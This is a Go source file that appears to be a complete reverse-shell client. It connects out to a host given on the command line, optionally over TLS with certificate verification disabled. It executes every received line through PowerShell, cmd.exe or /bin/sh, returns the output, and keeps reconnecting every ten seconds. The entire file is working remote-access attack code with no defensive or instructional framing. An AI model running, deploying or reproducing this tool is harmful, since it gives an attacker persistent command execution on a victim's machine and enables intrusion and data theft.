package main

import (
	"bufio"
	"crypto/tls"
	"fmt"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"time"
)

type Client struct {
	host       string
	port       string
	conn       net.Conn
	useTLS     bool
	reconnect  bool
	retryDelay time.Duration
	currentDir string
	shellType  string
}

func NewClient(host, port string, useTLS, reconnect bool) *Client {
	currentDir, _ := os.Getwd()
	return &Client{
		host:       host,
		port:       port,
		useTLS:     useTLS,
		reconnect:  reconnect,
		retryDelay: 10 * time.Second,
		currentDir: currentDir,
		shellType:  detectShellType(),
	}
}

func detectShellType() string {
	if runtime.GOOS == "windows" {

		cmd := exec.Command("powershell.exe", "-Command", "echo test")
		if err := cmd.Run(); err == nil {
			return "powershell"
		}
		return "cmd"
	}
	return "bash"
}

func (c *Client) Connect() error {
	address := net.JoinHostPort(c.host, c.port)

	var conn net.Conn
	var err error

	if c.useTLS {
		config := &tls.Config{
			InsecureSkipVerify: true,
		}
		conn, err = tls.Dial("tcp", address, config)
	} else {
		conn, err = net.Dial("tcp", address)
	}

	if err != nil {
		return err
	}

	c.conn = conn
	return nil
}

func (c *Client) Run() {
	for {
		err := c.Connect()
		if err != nil {
			if !c.reconnect {
				fmt.Printf("Failed to connect: %v\n", err)
				return
			}
			time.Sleep(c.retryDelay)
			continue
		}

		c.handleSession()

		if !c.reconnect {
			return
		}

		time.Sleep(c.retryDelay)
	}
}

func (c *Client) handleSession() {
	defer c.conn.Close()

	currentDir, _ := os.Getwd()
	c.currentDir = currentDir

	reader := bufio.NewReader(c.conn)
	for {
		c.conn.SetReadDeadline(time.Now().Add(5 * time.Minute))

		command, err := reader.ReadString('\n')
		if err != nil {
			return
		}

		command = strings.TrimSpace(command)

		if command == "" {
			continue
		}

		if command == "exit" {
			c.reconnect = false
			return
		}

		output := c.processCommand(command)

		c.conn.SetWriteDeadline(time.Now().Add(30 * time.Second))
		c.conn.Write([]byte(output))
	}
}

func (c *Client) processCommand(command string) string {

	if strings.HasPrefix(command, "cd ") || command == "cd" {
		return c.changeDirectory(command)
	}

	if command == "pwd" {
		return c.currentDir + "\n"
	}

	return c.executeCommand(command)
}

func (c *Client) changeDirectory(command string) string {
	parts := strings.Fields(command)

	var targetDir string
	if len(parts) == 1 {

		if runtime.GOOS == "windows" {
			targetDir = os.Getenv("USERPROFILE")
		} else {
			targetDir = os.Getenv("HOME")
		}
	} else {
		targetDir = strings.Join(parts[1:], " ")
	}

	if !filepath.IsAbs(targetDir) {
		targetDir = filepath.Join(c.currentDir, targetDir)
	}

	targetDir = filepath.Clean(targetDir)

	err := os.Chdir(targetDir)
	if err != nil {
		return fmt.Sprintf("cd: %v\n", err)
	}

	c.currentDir, _ = os.Getwd()

	return c.currentDir + "\n"
}

func (c *Client) executeCommand(command string) string {
	var cmd *exec.Cmd

	if runtime.GOOS == "windows" {
		if c.shellType == "powershell" {
			cmd = exec.Command("powershell.exe", "-NoProfile", "-Command", command)
		} else {
			cmd = exec.Command("cmd.exe", "/C", command)
		}
	} else {
		cmd = exec.Command("/bin/sh", "-c", command)
	}

	cmd.Dir = c.currentDir

	output, err := cmd.CombinedOutput()

	if err != nil {
		if len(output) > 0 {
			return string(output)
		}
		return fmt.Sprintf("Error: %v\n", err)
	}

	return string(output)
}

func main() {
	// Configurações padrão
	host := "localhost"
	port := "0000"
	useTLS := false
	reconnect := true

	if len(os.Args) > 1 {
		if os.Args[1] != "-s" {
			host = os.Args[1]
		}
	}
	if len(os.Args) > 2 {
		port = os.Args[2]
	}
	if len(os.Args) > 3 {
		if os.Args[3] == "tls" {
			useTLS = true
		}
	}
	if len(os.Args) > 4 {
		if os.Args[4] == "no-reconnect" {
			reconnect = false
		}
	}

	client := NewClient(host, port, useTLS, reconnect)
	client.Run()
}
